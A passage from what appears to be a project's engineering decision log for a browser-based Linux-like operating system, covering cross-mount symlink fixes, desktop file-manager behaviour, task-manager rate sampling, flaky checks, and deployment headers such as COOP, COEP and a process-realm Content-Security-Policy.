    `icons.mjs`' own 48-unit coordinates so the two are one design. **THE FLOOR IS DERIVED AND NOT
    CHOSEN**: `ICON_ART_MIN` is 48 because `view.icon` is 16 in Details, Small icons and List, and a
    `files` window in the DEFAULT mode creating NO data object is load-bearing — `www/m10.html`
    reads the kernel's global `DataMgr.bytes` as its proxy for a released drop payload.

327. **A DIRECTORY'S `mtime` MOVES WHEN AN ENTRY IS ADDED OR REMOVED, AND ITS `size` IS ITS ENTRY
    COUNT, SO ONE `lstat` ANSWERS "DID ANYONE ELSE TOUCH THIS".** Measured over the real
    `src/fs/vfs.mjs` under plain node: `applyOp`'s `stamp(dir)` is called by MKDIR, CREATE, SYMLINK,
    LINK, RMDIR, UNLINK and both sides of RENAME, and `VFS.#info` reports `inode.entries.size` for a
    directory. There is **no watch syscall in this ABI**, so a window that must notice a change
    polls — one `lstat` per `POLL_MS` against a `readdir` plus a rebuild. **BOTH FIELDS**, because
    `VFS.now()` is `Date.now()` and a create plus an unlink inside one millisecond leave the mtime
    where it was. **What neither field catches** is a rename WITHIN one directory in the same
    millisecond as nothing else; F5 remains, and comparing the listing itself costs a `readdir` per
    tick for a case a reader cannot produce by hand. A poll that re-listed unconditionally is a
    display list rebuilt five times a second, so `dirChanges` against `dirPolls` is the reading that
    tells the two apart.

328. **A SHORTCUT TO A LOCATION IS A SYMLINK AND WEARS ITS TARGET'S PICTURE; A SHORTCUT THAT RUNS A
    PROGRAM IS A `.desktop` LAUNCHER.** freedesktop reserves the extension for an `Exec=` with
    arguments, and this repository already prefers a symlink for a stored path — `vfs.symlink` puts
    its target in ONE journal record under that record's CRC-32, where an OPFS blob carries no
    integrity field at all (constraint 309). A symlink has no `Name` and no `Icon` field, so its
    LABEL is its filename and its PICTURE comes from where it POINTS: `iconOf` in
    `src/bin/files.mjs` asks `std.iconForPath(row.link, { isDir: row.linkDir })`, which costs one
    `readlink` and one following `stat` per link row and for no other row. The TYPE cell says
    **`LINK`** rather than the target's kind, because a reader deleting one needs to know it is a
    link — `unlink` takes the link and `rmdir` would take the directory — and `row.dir` is
    deliberately NOT set for a symlink for exactly that reason. `/` is the one directory that is not
    a folder (`ICON_BY_DIR`, one row): freedesktop's own name for that icon is `computer`.

329. **A SYMLINK WHOSE TARGET CROSSES A MOUNT POINT RESOLVES. IT DID NOT, AND THIS ENTRY IS THE
    CORRECTION.** Measured 2026-12-04 at a real prompt on the landing desktop, after the desktop
    drew a generic page where a folder belonged — **this is the DEFECT as it was found, kept
    verbatim**:

        $ ls -l ~/Desktop        lrwxrwxrwx 1 0 0 8 Programs
        $ ls ~/Desktop/Programs  ls: /home/nchafy/Desktop/Programs: ENOENT
        $ ls /usr/bin            cat clip ...
        $ cat /proc/mounts       provider /usr ro dev=5 ... opfs / rw dev=1

    `src/fs/vfs.mjs` resolved a symlink by splicing its target back into the path and continuing
    **inside its own tree**, and `/usr` is a different filesystem in the kernel's mount table — so
    the spliced `/usr/bin` was ENOENT on the journaled volume. A link to `/` or to anything under
    the session's tree stays on dev 1 and resolved.

    **THIS ENTRY READ "THE CONSEQUENCE IS A DESIGN CONSTRAINT AND NOT A BUG TO WORK AROUND", AND
    THAT WAS OVERRULED.** Real Linux crosses mounts, a Linux-shaped runtime is this project's
    premise, and the price of the constraint was visible: a shortcut to `/usr/bin` could not be a
    symlink and had to stay a `.desktop` launcher, against constraint 328's own rule that a
    shortcut to a LOCATION is a symlink. `docs/DECISIONS.md` §Corrections on the record is the
    precedent for a reversal kept rather than tidied away; `docs/research/` is append-only, so the
    correction lives here and the research still records what was found when.

    **THE FIX IS THAT AN ABSOLUTE TARGET IS NOT THE HOLDING FILESYSTEM'S TO RESOLVE.** A symlink
    target is a path in the whole namespace, and `this.rootIno` is the whole namespace's root only
    for the mount at `/`. `VFS.#lookup` now throws `CrossMount` — the target with whatever
    components still followed the link spliced on — and `walkCrossings` in `src/fs/mounts.mjs`
    re-routes it through the mount table and runs the operation again wherever it lands.
    `src/kernel/calls.mjs` `atPath` is the one driver, and the read-only test moved INSIDE it, so
    the mount that may refuse a write is the one the link points at and not the one it lives on.

    **IT COST `src/fs/` NO CAPABILITY, WHICH WAS THE RISK.** `MountTable` was already pure and
    already in `src/fs/` (resolution is a total function over a path and a table), `walkCrossings`
    calls no filesystem object — `step` is the caller's — and `scripts/fsfuzz.py`'s purity lint
    still reports all 8 modules pure. The walk is therefore drivable under plain Node:
    `bench/fs-fuzz/hosttest.mjs` scores 22 cross-mount clauses against real VFS instances and a
    real mount table in milliseconds.

    **THE BOUND IS `MAX_LINKS` CROSSINGS, the same constant bounding the links followed inside one
    filesystem.** A cycle of absolute links is now invisible to every individual filesystem — each
    hop is a legal one-hop crossing out of its own tree — so the walk is what refuses it: measured,
    a chain of 40 crossings resolves and 41 answers ELOOP. The exact POSIX reading, ONE budget of
    40 over the whole walk, was rejected on price: `hops` would have to be threaded through the
    options of every mutating VFS method, all twelve of `calls.mjs`' `decide` closures and `TmpFS`'s
    forwarding, about twenty-five edits whose only effect is on chains no reader can produce. Both
    layers are bounded by the same constant, so a cycle terminates whichever way it is built.

    **TWO THINGS STILL DO NOT CROSS, AND BOTH ARE REFUSALS RATHER THAN WRONG ANSWERS.**
    `rename` and `link` hold two paths where a walk restarts with one, so a crossing met inside
    them falls out as `CrossMount`'s own code, **-EXDEV** — true of the gesture unless both ends
    cross to the same mount, and chosen over a restart that would have moved the mount under `from`
    while `to` kept the rel it was resolved for. And `realpath` on a path under `/tmp` is **-ENOSYS**
    as it always was: `LEXICAL_REALPATH` is `[proc, dev, provider]`, `TmpFS` carries no
    canonicalizer, and the refusal is taken before the filesystem is called, so nothing is asked to
    cross. A relative target climbing out of a non-root mount with `..` still clamps at that mount's
    root; nothing in this repository creates one, because `src/kernel/synth.mjs` throws EIO on a
    LINK node and the only other symlink-bearing mount is `/tmp`.

    **IT WAS FOUND BY LOOKING AT THE DESKTOP** — the icon was wrong and every registered check was
    green (`docs/PRACTICES.md` P12). It is a check now: `scripts/check.py --only m3`'s `crossmount`
    section, 33 calls from inside a real process, with `--negative no-cross-mount` serving
    `src/fs/vfs.mjs` with the pre-fix branch back (6 red, 54 intact).

330. **A WINDOW HOLDING `WROLE_DESKTOP` MUST NOT NAVIGATE. ACTIVATING A DIRECTORY ON IT SPAWNS A
    WINDOW.** A desktop has no Back button, no address strip and nothing to scroll — the chrome is
    suppressed by construction (constraint 323) — so a `relist` on it is a one-way trip: the
    wallpaper becomes a file listing a reader cannot leave. Measured 2026-12-04, after the Computer
    shortcut became a symlink to `/` (constraint 328) and a double-click reached the directory
    branch: `check_m14`'s own evidence came back with the desktop drawing
    `['bench', 'dev', 'home', 'proc', 'tmp', 'usr']` beside a window titled `files — /`. **IT WAS
    LATENT BEFORE THAT AND NOT INTRODUCED BY IT**: a plain FOLDER on the desktop reaches the same
    branch and was unreachable only because the default desktop ships none. The `.desktop` launchers
    the shortcuts replaced did the right thing by accident — `Exec=files /` SPAWNS — which is what
    every desktop on every system does, and what `src/bin/files.mjs`'s `activate` now does for both
    a directory and a symlink to one when the process is the desktop.

331. **THE SEPARATOR IN THE ADDRESS TRAIL IS A LITERAL `/`, DRAWN AS TEXT.** It was two
    `DL_FILL_RECT`s whose strokes sat at `x + 1` and `x + 2` — upper-LEFT to lower-RIGHT, a
    **backslash** — under a comment that called it a chevron. A reader saw `/ \ usr \ bin` and
    asked that the filesystem always use `/`. No font was involved, so it was a drawing defect and
    not a rendering one. A TEXT RUN rather than corrected strokes: `/` is the separator the paths
    themselves use, so the trail and the typed path field — the same rectangle in two states — stop
    disagreeing, and one glyph needs no hand-rolled geometry that can be wrong in a new way. **ITS
    WIDTH COMES FROM `MONO_ADVANCE_PER_PX` AND NOT FROM M19's TABLE**, which is the opposite of the
    obvious choice and is the file's own argument: `advanceWidth` is indexed in SURFACE px and every
    number in that block is CSS px, so asking the table there is the ratio-shaped error that cost
    M11, M12 and M16. It sits in the `CRUMB_PAD` gap `crumbSegments` already leaves, so no segment's
    `x` or `w` moves, `crumbHit` — its declared inverse — is untouched, and a separator is NOT a
    row of `account.crumbs`, which is the list a press indexes.
## What the rates view measured

332. **A RATE IS COMPUTED IN THE VIEWER FROM TWO READINGS OF A MONOTONIC COUNTER, AND THE KERNEL IS
    NEVER ASKED FOR ONE.** `top`'s %CPU is "the task's share of the elapsed CPU time **since the last
    screen update**" (<https://man7.org/linux/man-pages/man1/top.1.html>) and macOS `top` makes the
    same thing an explicit mode — `-d`, "count events relative to the previous sample" (top(1),
    macOS 26.7.2). Neither kernel publishes a rate, and this one must not either: it cannot know a
    reader's sampling cadence, `/proc` is regenerated per read and never cached, and constraint 72
    keeps the trace ring clock-free. **THE DIVISOR IS THE MEASURED INTERVAL AND NEVER THE NOMINAL
    ONE.** `src/bin/taskmgr.mjs` refreshes when AT LEAST `REFRESH_MS` has passed, so the real
    interval slips whenever the tab is backgrounded, the process is parked or the kernel is busy —
    and dividing by the nominal figure OVER-reports by exactly the slip, which makes a saturated
    system the case it lies about worst. Measured: the same counter deltas over 4,000 ms read **125
    calls/s** against the nominal divisor's **500**, a factor of four with every figure on screen
    looking entirely plausible (`bench/m26-rates/probe.mjs --control`, which moves that one clause
    and no other).

333. **THE FIRST SAMPLE HAS NO PREDECESSOR AND MUST NOT READ ZERO, AND A MEASURED ZERO MUST NOT READ
    AS UNKNOWN.** Two claims about one process — "idle" and "not yet measured" — and a reader who
    cannot tell them apart kills the wrong one. The mark is `UNKNOWN_CELL`, `src/bin/files.mjs`'
    mark for a statted row with a zero stamp, which is the SECOND reader of a convention whose one
    definition belongs in `src/libos/std.mjs` (recorded in CLAUDE.md §Known second copies; the move
    is blocked on the fact that no program imports `src/libos/` statically — std arrives as
    `env.std` at run time and both copies are needed at module scope). **A BACKWARDS COUNTER IS AN
    INCOMPARABLE SAMPLE AND NOT A NEGATIVE RATE**: one interval of the mark, then it recovers. It is
    *not* a pid-reuse guard — pids here are monotonic and never reused (`src/kernel/table.mjs:98`)
    and the counters are monotonic by construction, since `finish` adds a `read`'s return only when
    it is non-negative (`src/kernel/kernel.mjs:254`). The live route is `readTable`'s own
    absent-field-reads-zero rule, which would print a process's whole lifetime as a negative rate.

334. **A WIDENED COLUMN HEAD GROWS LEFTWARD INTO ITS NEIGHBOUR, SO RENAMING FOUR HEADS MOVED FOUR
    ANCHORS.** `CALLS` → `CALLS/s` is two glyphs, and the figure columns are right-anchored. Measured
    at size 11 against `src/kernel/advance.mjs`'s own table: the pre-rates grid had **0.02 CSS px**
    between `STAT`'s longest value (`spawning`, 53.0 px) and `CALLS`' head — touching — and the
    re-anchored grid has **4.66 px**, with `PROG`'s room unchanged at 188 px. **A TENTH COLUMN DOES
    NOT FIT**, which is why htop's `TIME+`/`CPU%` pair (htop(1) 3.5.3,
    <https://github.com/htop-dev/htop/blob/3.5.3/htop.1.in>) is not copied: a cumulative `KRNLms`
    needs 46.4 px plus a gap and every gap in the right block is already under 17, so it is paid for
    out of `PROG` — **137 px instead of 188, 20 characters of program name instead of 28**. The
    totals stay in `/proc/<pid>/status`, which is where a cumulative counter belongs. **AND A
    PERCENTAGE NEEDS A GLYPH BOUND THAT IS NOT A CLAMP**: `toFixed(1)` is unbounded in width and a
    1,000,000.0 draws nine glyphs out of a column priced for six, over `READ/s` — so an off-scale
    figure reads `>999`, which says the figure left the scale where a clamp to `100.0` would assert
    saturation. This kernel services syscalls on one thread, so above 100% is a measurement fault
    and never a busy system; hiding it would hide the fault.

335. **A DESKTOP'S ARRANGEMENT GRID IS BOUNDED BY ITS VIEWPORT AS WELL AS BY ITS LISTING, AND THE
    LISTING BOUND ALONE TOOK FIFTEEN OF SIXTEEN COLUMNS AWAY.** `gridOf` in `src/bin/files.mjs`
    bounded an arranged grid's runs by `ceil(n / lanes)`, which is right for a FOLDER — everything
    past the listing is scrolled-to space — and is a CEILING rather than a floor for a window with
    no space past its own edges. A desktop's `run` is its COLUMN (`DESKTOP_VIEW` is `FLOW_COLUMNS`,
    so `lane` fills downwards), so four icons gave `runs: 1` and `cellAtPoint` clamped every release
    into the icon column. Measured on the bare URL, Chrome headless, 2026-12-08: with the bound
    restored (`--control desktop-one-column`) a drag of `Programs` AIMED at `{lane: 9, run: 0}` of a
    `{lanes: 10, runs: 1}` grid was released at **x = 46** — the icon column — and `gridOf` with the
    fix answers `{lanes: 9, runs: 16}` where the same call answered `runs: 1`. **IT WAS NEVER ABOUT
    WHICH OF THE TWO ARRANGEMENT PATHS RAN**: `Home`, which publishes no data object, was clamped
    into the same column by the same arithmetic as `Programs`, which publishes one — so the first
    reading of the report, that an icon with bytes could not be arranged, was FALSIFIED by the
    measurement that was supposed to confirm it. Reported as "i can't really move files in the
    desktop in grid like manner", with `bench/m26-desktop/probe.py` **15 of 15 through it**, because
    its one arrangement clause aims at the FIRST free cell and that cell is inside run 0.
    `DESKTOP_VIEW.fills` is the difference as data and the bound is the larger of the two, so every
    cell is on screen OR reachable by the scroll and `lanes * runs >= n` still holds. No other view
    moved: `medium` at 470x570 / n=13 is still `{lanes: 4, runs: 4}` and `large` still `{runs: 5}`.

336. **A DRAG IMAGE APPENDED TO `document.body` CANNOT MATCH A RULE SCOPED TO THE DESKTOP, SO THE
    CHIP A READER DRAGS WAS UNSTYLED TEXT.** `src/wm/aero.mjs` carried `.aero-desktop .drag-image`
    while `install` puts that class on the DESKTOP ELEMENT and `WinHost`'s `#dragBegan` appends the
    chip to `document.body` — making the chip the desktop's SIBLING, which no descendant selector
    reaches. Measured: dressed, `dragme.txt` draws a 76x22 box with `background rgba(16,38,62,.82)`,
    a 1 px light ring, `padding 3px 7px` and 12 px Segoe UI; undressed, an 84x21 box with
    `rgba(0, 0, 0, 0)`, `box-shadow: none`, `0px` padding and the page's inherited 14 px monospace.
    **THE UNDRESSED BOX IS THE LARGER OF THE TWO**, so a clause asserting the chip's SIZE passes on a
    coincidence and the reading must be a computed style. Scoping by the SHEET is what keeps the rule
    Aero's: it exists only on the pages that call `install`, and `www/m10.html` — the one page with a
    `.drag-image` rule of its own — is not one of them. Appending the chip inside the desktop is the
    other fix and is worse: `position: fixed` is viewport-relative only while no ancestor establishes
    a containing block. **FOUND BY A CONTROL SCORING ITS OWN DECLARATION**: `--control
    no-kernel-name` declared that a nameless chip would still be a blank pill, and the run measured
    `{w: 0, h: 0}`. `bench/m26-dragname/probe.py --control undressed-chip` is the defect as a world,
    4 of 5, moving `theChipIsDressed` alone while both name clauses hold.

337. **A RAW READ IS NOT ONE LINE, AND RETURNING AT THE FIRST NEWLINE DROPS EVERY LINE AFTER IT.**
    With `ICANON` off, `read` answers whatever has ARRIVED — not one committed line, which is the
    only thing the canonical discipline ever hands back. A reader typing ahead of a running command,
    or a driver sending keys with no gap between them, puts two or three lines in one buffer.
    Measured in `src/bin/sh.mjs`'s own line editor, Chrome headless, 2026-12-10: `echo a1\necho
    a2\necho a3\n` typed as one burst ran `echo a1`, ran `echo a2`, and **never ran `echo a3`** —
    with every character of a3 on screen. That is the worst picture available, because the reader
    sees their command and no sign that it did not run. The unread tail must be STASHED and consumed
    before the next read, and a signal must clear it, which is what the discipline does with its own
    pending line. `bench/m30-term/tab.py --control drop-type-ahead` is that world, moving
    `theTypeAheadLinesAllRan` alone.

338. **A TERMINAL'S OWN `ls /usr/bin` ANSWERS ENOENT ABOUT ONCE IN FOUR RUNS, AND IT IS THE PROVIDER
    MOUNT AND NOT THE SHELL.** `scripts/check.py --only m5` fails intermittently with
    `pipeline ok - {'why': '/usr/bin: ENOENT'}`. Measured 2026-12-10 across six runs: **ok, BROKEN,
    ok, FAIL, ok, ok, ok** — one genuine FAIL and one BROKEN (which measured nothing) in seven. The
    address is `bench/m5-sh/program.mjs:144`, `env.std.listDir(env, "/usr/bin")` in the
    ORCHESTRATOR, and `runSh` is at `:152` — so **the listing fails before any shell process starts
    and `src/bin/sh.mjs` cannot be the cause, by construction**. `/usr` is mounted over the `local`
    provider by genuine ranged GETs (`src/kernel/providerfs.mjs`), and `mountProvider`'s capability
    probe refuses to mount at all when a server answers a range with the whole file — the hazard
    `bench/m26-desktop/probe.py`'s `serve_repo` docstring already records from a different door. It
    is RECORDED and not fixed: the symptom is a mount that did not happen, the suite passed 34 of 34
    in the same session, and a flake chased without a reproduction is a day spent the way the
    `pkill` one was. First seen by a delegate whose own change was in `sh.mjs`, which is exactly the
    reading the structural argument above refutes.

339. **A RENAMED SYSTEM PATH LEAVES A TREE BEHIND, AND THE SILENCE IS A SECOND DEFECT — CONSTRAINT
    28 FACING THE OTHER WAY.** `/Users/Default` was `SEED_DEST` until M26. The seed runs once per
    volume and 28 forbids installing over a tree a reader has edited, so an existing volume is
    correctly NOT migrated — and the only way to learn that two trees existed was to read the
    filesystem, which is how the owner found it. So a rename of a path the system creates MUST
    publish the old name's state at boot, and MUST say nothing when the old name is absent.
    **A MIGRATION MUST NOT BE AUTOMATIC AND MUST REFUSE RATHER THAN OVERWRITE.** Measured at a real
    prompt 2026-12-10: with `mine` in `~/note.txt`, `mv /Users/Default/note.txt ~/` left
    `cat ~/note.txt` reading `old-note` — `vfs.rename` has no `RENAME_NOREPLACE` and over a plain
    file refuses NOTHING (311), so the reader's current file is destroyed with no errno and nothing
    on screen. A move from `/Users` to `/home` does NOT answer -EXDEV (same mount, so 329 does not
    apply), which is what makes the hazard reachable at all. The command is `src/bin/oldhome.mjs`:
    a RECURSIVE walk, because the old tree is a copy of the base and a top-level-only move refuses
    every name and moves nothing a reader made; a userland pre-check per destination, in `apply` as
    well as in `plan` because a plan trusted at the rename is a TOCTOU window as wide as the report
    a reader was reading; and `rmdir` as the ONLY cleanup guard, because it answers ENOTEMPTY where
    `rename` refuses nothing and a recursive delete would destroy the files the same run had just
    refused to overwrite. `bench/legacy-home/probe.py` is the gate — 16 clauses over three loads of
    the bare URL, six controls, and `--control merge-clobbers` is the world where the reader's bytes
    are gone.

340. **THE ROOT IS FHS-SHAPED, `/bin` IS A SYMLINK THAT REALLY LOADS A PROGRAM, AND `/etc` IS
    READ-ONLY.** The root was `bench dev home proc tmp usr` and is now
    `bench bin@ dev etc home proc tmp usr var`. `/bin -> /usr/bin` is the merged-`/usr` layout every
    current distribution ships, and **the symlink was measured before it was trusted**, because
    constraint 329 is this project's record of a cross-mount symlink resolving to nothing: at a real
    prompt, `ls -la /bin` answers 35 rows identical to `/usr/bin`'s with a mode beginning `l`,
    `/bin/ls /usr` lists the base, and `/bin/echo` RUNS — so resolution crosses the mount for
    `readdir` and for `SYS_spawn`'s program load alike (`atPath` → `walkCrossings`). The cost is
    329's own: `rename` and `link` answer -EXDEV through a crossing, so `mv /bin/x y` is refused
    where the narrower EROFS would be the better reason. **`/var` IS EMPTY AND THAT IS THE CLAUSE**:
    nothing here writes system-wide variable data and `src/bin/pkg.mjs` keeps its database
    per-session under `<home>/var/lib/pkg`, mirroring `/var/lib/dpkg` correctly. **`/etc` IS A
    SECOND PROVIDER MOUNT AND SO IS `MNT_RO`** — `mkdir /etc/x` answers EROFS — which is honest
    about a system with no writable system configuration and is the thing to revisit the moment it
    has any; the route was chosen because `/etc/skel`'s two `.desktop` files are provider-served
    bytes, and a writable `/etc` would need them COPIED into the volume at boot, asking constraint
    28's question a second time about a tree a reader may have edited. `bench/m31-fhs/probe.py` is
    the gate: 30 clauses and 7 controls, `--control bin-as-a-directory` and `--control etc-unmounted`
    each moving exactly its declared set. `/opt` and `/usr/local` are still absent and are recorded
    in that probe's own spec table as measured absences rather than oversights.

341. **THE DEPLOYED ORIGIN AND `scripts/serve.py` MUST READ ONE `_headers` FILE, AND THE BRANCH THAT
    DID IT CANNOT BE MERGED AS IT STANDS — MEASURED, 24 OF 34 CHECKS.**
    `origin/worktree-preflight-isolation` (`33e35ec`, 2026-12-11) is the only branch in this
    repository that carries functionality `main` lacks, and it is worth having: it reports that the
    deployed origin sent neither COOP nor COEP, so `SharedArrayBuffer` was undefined and the
    preflight failed four rows, and it makes `serve.py` read the same `_headers` the host reads so a
    local context and production cannot disagree. **It also fixes a live-looking check**: the
    preflight's Atomics row read PRESENT in that broken context, because `Atomics` is a global
    whether or not shared memory can be constructed; it now asserts an atomic op on a SAB-backed
    view.
    **WHAT BLOCKS IT IS THREE COLLISIONS, each measured on 2026-12-11:**
    (a) **That branch sets `--root` default to `www`**, and `main`'s is `REPO`. The repo-root default
    is deliberate and documented — `www/m0.html` imports `/src/abi.mjs` and `/bench/...` and cannot
    be served from `./www` — so the branch's `www/_headers` placement is right for ITS server and
    wrong for `main`'s, which reads `<root>/_headers` and exits at startup when it is absent.
    (b) **`ISOLATION_HEADERS` is a contract the branch deletes.** `scripts/check.py` imports it in
    four places as "the one definition of the pair; it is imported, never restated", and the branch
    replaces the constant with a loader. Deriving `ISOLATION_HEADERS` from `_headers` satisfies both
    — one source, one importable name — and `check.py` then needs no edit.
    (c) **`Handler.isolation_headers` defaulting to `()` puts nothing on the wire for the suite.**
    `check.py` constructs `Handler` and `Server` directly and never runs `main()`, so the load in
    `main()` never happens. **check.py's own preflight gate caught this and refused to measure**:
    *"serve(isolate=True) did not put COOP and COEP on the wire … nothing was measured, so the
    absence of failure means nothing"* — the harness-honesty rule earning its keep.
    Resolving (a)-(c) still left **10 passed / 10 failed / 14 BROKEN**, so the remaining cause is in
    `www/index.html`'s preflight rewrite and is unmeasured. The cherry-pick was reverted; `e379076`
    is green at 33 of 34. The next attempt should port the IDEA — `_headers` as the one definition,
    the Atomics row asserting an op — rather than the commit.

342. **A DOUBLE-CLICK CAN FAIL TO RE-LIST UNDER SUITE LOAD, WHICH IS A THIRD INTERMITTENT AND NOT A
    DEFECT IN `files`.** `scripts/check.py --only m18` is 38 of 38 run alone, twice, measured
    2026-12-11 — and the same check inside a full sweep reported two clauses red,
    `theTreeIsTheFixture` and `theDirectoryReListed`, with `childRows` identical to `rootRows`: the
    double-click was delivered and the window did not re-list. It joins constraint 338's
    `/usr/bin: ENOENT` (about 1 run in 4) and the `syscall` check's p99 latency ceiling (about 1 in
    3 on a loaded machine). **All three are load-shaped and all three pass alone**, so a single red
    in a full sweep is not evidence about the tree until the check is re-run by itself — which is
    `docs/PRACTICES.md` P8's rule, and these are its three live signatures.

343. **A PUBLISH MANIFEST DERIVED FROM IMPORTS SHIPS A HALF-PRODUCT THAT BOOTS, AND ONLY A CHECK
    THAT BOOTS THE ASSEMBLED BYTES CAN SEE IT.** `www/index.html` names exactly one absolute path,
    `/www/shell.mjs`, so a static scan of the page's module graph reaches `www/` and `src/` and
    stops. **But the kernel fetches by URL at RUN TIME**, and `BENCH_ENTRIES` in
    `src/kernel/providerfs.mjs` maps four `bench/*/program.mjs` files into `/bench`, mounted
    whenever `cfg.bench === 1` — which `www/shell.mjs`'s `bootShell` passes for the landing desktop.
    Those four files are OS filesystem content and not harness, however their path reads.
    **Measured 2026-12-11 with those rows omitted from the manifest**: the site reported
    `phase: live`, `errors: []`, drew its icons, and `/proc/mounts` came back ONE MOUNT SHORT —
    `/bench` absent, nothing refused anywhere, no console error. A reader would meet a desktop that
    works until they look for something that is not there.
    So a publish manifest MUST name the run-time rows, and it MUST derive them from
    `providerfs.mjs` rather than restate them — `scripts/publish.py`'s `PROVIDER_MANIFEST` parses
    all 62 `path:` rows by regex and refuses an empty parse. The gate is
    `bench/m30-endpoint/probe.py`'s `theKernelMountedEveryTreeItAdds`, and
    `scripts/publish.py --omit providers` is the world: **16 of 17, moving exactly that one clause
    while every other clause including the desktop's own icons stays green.** That narrowness IS the
    finding — every reading short of booting the assembled directory calls this site shippable.
    **Three defects in the publisher itself were found by RUNNING its refusal paths, not reading
    them**: `shutil.rmtree` on an arbitrary `--out` (a planted `precious.txt` is what proved the
    guard), a leak branch made unreachable because `md` and `js` were missing from the reference
    extension set, and — once that was widened — a second unfetched reference the first draft could
    not see. The two remaining unfetched references are attack fixtures for capabilities
    `src/libos/lockdown.mjs` deletes, and each allowance carries a GUARD needle in that file so it
    expires loudly rather than becoming a stale exemption.

344. **A DEPLOYED ORIGIN SERVING A SUBDIRECTORY OF THE REPOSITORY ANSWERS 200 AND BOOTS NOTHING,
    AND THE WHOLE SUITE IS GREEN THROUGH IT, BECAUSE EVERY REGISTERED CHECK SERVES THE REPOSITORY.**
    Measured 2026-12-11 against <https://nickchafy.com/>, whose Cloudflare Pages output directory
    was `www`:

    | request | answer | what it costs |
    | --- | --- | --- |
    | `/` | 200, `text/html`, 15,410 bytes | the landing page, so it LOOKS like the product |
    | `/www/shell.mjs` | **404** | the ONE module `www/index.html` imports |
    | `/src/abi.mjs` | **404** | the kernel, the ABI and the window manager, all of it |
    | `/_headers` | **404** | so neither COOP nor COEP was on the wire |
    | `Cross-Origin-Opener-Policy` | **absent** | `SharedArrayBuffer` is undefined — no kernel is constructible |
    | `/shell.mjs` | 200 | which is what identifies the root as `www/` |

    **Each of the three is independently fatal and all three were live at once.** The page's own
    refusal text already named the cause — *"Serve the REPOSITORY ROOT (`scripts/serve.py`): `/src/`
    sits outside `www/`"* — which is the one reason the failure reads as a sentence rather than a
    blank screen (283's rule paying out at the host).
    **`scripts/serve.py --root` IS WHY NO CHECK COULD SEE IT.** Every registered check and every
    bench harness serves the repository root, where `/src/` and `/www/` are both reachable, so the
    suite measures a world no reader visits. This is constraint 40's second-engine bill arriving for
    the SERVER instead of the browser: a gate on the path a reader takes has to BE that path.
    `bench/m30-endpoint/probe.py` is the gate, and it boots the ASSEMBLED directory for exactly this
    reason — it is 18 of 18 on `scripts/publish.py`'s output and would be 0 on the directory that
    was deployed.
    **THE ORIGIN IS AN ASSETS-ONLY WORKER AND THE DIRECTORY IS NAMED IN THE REPOSITORY**:
    `wrangler.toml`'s `[assets] directory = "./build/publish"`, with no `main`, because the whole
    product is static files and there is no server-side code. The failure mode of forgetting the
    build command is a deploy that FAILS rather than one that publishes a half-product, because
    `build/publish` will not exist. That asymmetry is the whole reason to commit the file: a failed
    deploy leaves the previous one up and says so, where a silent subdirectory upload serves a
    desktop that cannot boot.
    **THE FIRST ATTEMPT AT THIS FAILED FOR A THIRD REASON AND THE BUILD LOG IS WHAT NAMED IT.**
    `python3 scripts/publish.py` ran clean on Cloudflare's own image — 113 files, 2.5 MiB, 0.7 s,
    *"Success: Build command completed"* — and then the deploy command `npx wrangler deploy` answered
    *"Missing entry-point to Worker script or to assets directory"*, because a Worker deploy wants a
    script or an `[assets]` block and the file declared neither. **The error printed the fix
    verbatim**, which is why that config is confirmed by wrangler 4.173.1 itself rather than by a
    local dry run — the local Node here is 18.20.2 and wrangler 4 requires 22.19.0, so no dry run was
    available and none was needed.

345. **A WORKER SERVING STATIC ASSETS APPLIES `_headers`, AND THE TWO SETTINGS THAT WOULD SILENTLY
    DISARM IT ARE BOTH LEFT AT THEIR DEFAULTS ON PURPOSE.**
    [Cloudflare's static-asset headers](https://developers.cloudflare.com/workers/static-assets/headers/)
    honour a `_headers` file at the assets root, in exactly the form `scripts/publish.py` generates
    — which is what makes COOP and COEP, and therefore `SharedArrayBuffer`, reachable without a
    Worker script. Two keys in `wrangler.toml` would take it away with no error anywhere:
    - **`run_worker_first` MUST NOT be set.** Cloudflare does not apply `_headers` to a response a
      Worker generates. Turning it on drops both isolation headers and with them every kernel in the
      system, and the page's own preflight is the only thing that would report it.
    - **`not_found_handling` MUST stay `"none"`.** `"single-page-application"` answers 200 with
      `index.html` for every unmatched path, so `/CLAUDE.md` and `/docs/CONSTRAINTS.md` would serve
      the operating system in their bodies. The twelve "is not published" clauses in
      `bench/m30-endpoint/probe.py` are the gate; a reader without them sees a site that looks right
      while every repository path is fetchable.
    **Neither is a line of configuration, which is what makes them worth writing down**: an absent
    key leaves no trace in a diff, so the reason it is absent has to live beside it. Both are
    recorded in `wrangler.toml`'s own comments, where the reader meets them.

346. **M6 IS TWO HALVES AND ONLY ONE OF THEM TRAVELS IN THE FILES, SO THE DEPLOYED PROCESS REALM HAD
    NO POLICY AT ALL AND EVERY REGISTERED CHECK WAS GREEN THROUGH IT.**
    `src/libos/lockdown.mjs` strips a process realm's bindings and ships with `src/`. The realm's
    Content-Security-Policy is a RESPONSE HEADER (187, 188), so it exists only where a server sends
    it — and it was sent by `scripts/serve.py` and by nothing else. Measured 2026-12-11 against
    <https://nickchafy.com/src/libos/process.mjs>: `HTTP/2 200`, both isolation headers on the wire,
    **no `content-security-policy`**.
    **WHAT THAT COST IS NAMEABLE, because `TARGETS` does not cover it.** `lockdown.mjs`'s list
    removes `fetch`, `XMLHttpRequest`, `importScripts`, `indexedDB`, `caches`, `WebSocket` and
    `Worker`; it does NOT remove `eval` or `Function`, and nothing in the realm bounds a computed
    `import(expr)`. Those three are the policy's alone — `script-src 'self' blob:` carries no
    `'unsafe-eval'` — so every deployed process realm could evaluate text no linker checked, which
    is the whole of what 187 and 199 bought. 344's shape exactly: the fault is in a response header,
    and every check serves `serve.py`.
    `scripts/publish.py` now generates a SECOND `_headers` rule, `PROCESS_REALM_RULE`, derived from
    `serve.py`'s `PROCESS_REALM_PREFIX` and carrying its `PROCESS_REALM_CSP`.
    **THE SCOPE IS THE DESIGN AND A WIDER RULE WOULD BREAK THE SYSTEM rather than over-apply**:
    `connect-src 'none'` on `/src/kernel/kernel.mjs` stops the kernel fetching a provider, and on the
    document stops it loading at all. So `/*` MUST carry no policy, and that is a SEPARATE clause
    from the policy being present — `bench/m30-endpoint/probe.py`'s
    `theHeadersFileCarriesTheProcessRealmPolicy` and `theHeadersPolicyIsScopedToTheRealmAlone`, one
    control each.
    **AND IT IS MEASURED NOW: MATCHING AND SELECTION AGREE.** With the rule deployed, on
    `https://nickchafy.com` with `curl --path-as-is -sSI`: `/src/libos/process.mjs` answers 200 with
